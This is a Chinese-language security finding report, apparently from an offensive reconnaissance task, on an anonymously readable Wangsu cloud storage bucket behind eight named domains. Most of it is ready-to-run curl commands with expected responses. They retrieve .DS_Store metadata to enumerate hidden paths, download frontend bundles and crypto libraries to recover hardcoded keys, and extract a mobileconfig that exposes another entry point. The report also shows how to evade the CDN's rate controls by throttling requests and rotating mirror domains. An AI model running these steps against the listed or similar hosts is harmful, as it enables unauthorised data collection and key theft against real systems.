# 网宿 WCS 静态桶匿名读取：暴露内部发布物与 .DS_Store 元数据（8 域同桶）

## 定性
网宿 WCS（Wangsu Cloud Storage）对象存储桶对匿名请求开放「对象读取」：8 个自定义加速域共享同一桶命名空间，除业务图片/APK 外还托管了不应公开的内部发布物。桶列举与匿名写均关闭（见阴性对照），影响限于读与元数据泄露。

## 前置条件
- 目标有网宿 WCS 加速域名。特征：错误响应体 `{"code":"400","message":"Bad Request"}` + 响应头 `X-Errno: WCS_D_00xx`（404 也带 `WCS_D_0044`）
- 无需任何凭据 / Referer / X-Forwarded-For
- 该 CDN 对突发请求丢包：**请求间隔 ≥3.2s**，并跨镜像域轮换

## 复现步骤与判据（照抄即可）

### ① 匿名读 macOS 目录元数据
```bash
curl -sSk --noproxy '*' -I https://ws1001-qnn7q-wso2s.zxkjhm.com/ng181/.DS_Store
# 判据：HTTP/1.1 200 OK
#   Content-Type: application/octet-stream;charset=UTF-8
#   Content-Length: 18436
#   ETag: "946a319aa8b4e2df9dc068682b468952"
#   Last-Modified: Sat, 02 Mar 2024 11:09:13 GMT
curl -sSk --noproxy '*' https://ws1001-qnn7q-wso2s.zxkjhm.com/ng181/.DS_Store -o ds.bin
file ds.bin   # → "Apple Desktop Services Store"
# .DS_Store 可用解析库还原目录树，继续枚举桶内隐藏路径
```

### ② 桶内 index 副本 → 泄露前端资产宿主与发布清单
```bash
curl -sSk --noproxy '*' https://ws1h.fnlvge.com/ng181/index.html -o idx.html
# 判据：200 / 7987B；内容含
#   <meta name=app-name class=decode_content data-code="rbjLDMDw+PS6xMpHwaZIGg==">
#   <meta name=service-name class=decode_content data-code="B38AB+HR0NDUdCM6a26ChUy7z2hfGItvGtkH/LzBDXk=">
#   <script src=http://app.huanghb.com/distng/static/js/app.71bd3b04.js>
# 以及 http://app.huanghb.com/distng/js/{aes.js,cry.js,guagua.js,NIM.js} 引用
# → 顺藤摸瓜抓加密库做前端密钥还原
```

### ③ 桶内托管完整前端 dist 发布物
```bash
curl -sSk --noproxy '*' https://ws1hoss.hldylbx.com/ng181/distng/static/js/app.71bd3b04.js -o app71.js
# 判据：200 / 109891B（完整 Vue 打包产物），尾部含 f1e0 模块 baseUrl/baseApi/APPID 配置结构
# → 可离线还原接口面、硬编码密钥
```

### ④ mobileconfig 直接带出第二台 H5 入口
```bash
curl -sSk --noproxy '*' https://ws1hoss.hldylbx.com/test/index.html -o mc.html
# 判据：200 / 295579B，文件头为 CMS 签名 + XML plist：
#   ConsentText=C7娱乐、PayloadType=com.apple.webClip.managed、
#   URL=https://149.30.164.94:52021?isMINIAPP=1&channel=1_3
# 同目录还有 /test/bnorn2h_njxnk_com_1_3_signed.mobileconfig（145181B）
```

### ⑤ 同桶判定（8 域一桶）
对已知域请求同一对象并比对字节数（如 /images/nglogo.png=20360B、/c7/app/2h338v6dfv1.apk=128832844B），
字节数一致即同命名空间。已知镜像域：
- ws1001-qnn7q-wso2s.zxkjhm.com
- ws1h.fnlvge.com
- ws1hoss.hldylbx.com
（另 5 域见任务资产表）——打到任意一个域 = 打到全部 8 个域背后的同一个桶

### 阴性对照（别浪费时间）
- 桶列举：`GET /?list-type=2` 及 ?prefix= / ?acl / ?uploads / ?policy / ?versioning 等共 12 种
  → 全部 `HTTP 400 {"code":"400","message":"Bad Request"}` + `X-Errno: WCS_D_0020`
- 匿名写：`PUT /t731_probe.txt` 与 multipart `POST /`
  → 全部 `HTTP 405 {"code":"405","message":"Method not allowed"}`
- `HEAD` 随机不存在的键 → 404 + `X-Errno: WCS_D_0044`（对象存在性预言机仍可用）

## 失败常见原因
- 对象返回 404/403：发布物已被回收或桶加了鉴权 → 对应子项结论失效
- 连接中断/丢包：CDN 突发风控 → 加大间隔到 3.2s+，换镜像域继续
- 400 + `X-Errno: WCS_D_0020`：WCS 对列举类请求的正常拒绝码，不是自己请求写错了

## 证伪条件
若 /ng181/.DS_Store 或 distng 发布物返回 404/403（被回收/加鉴权），或多个域对同一对象字节数分叉（非同桶），对应子项结论作废。

## 实测记录
2026-11-03 08:19-08:38 UTC，ARTEX 工作机（macOS arm64）curl 8.x -k --noproxy '*' 直连，3.2s 节流、7 个镜像域轮换；落盘 ng181_dsstore.bin / ng181_index.html / test_index.html / app71.js。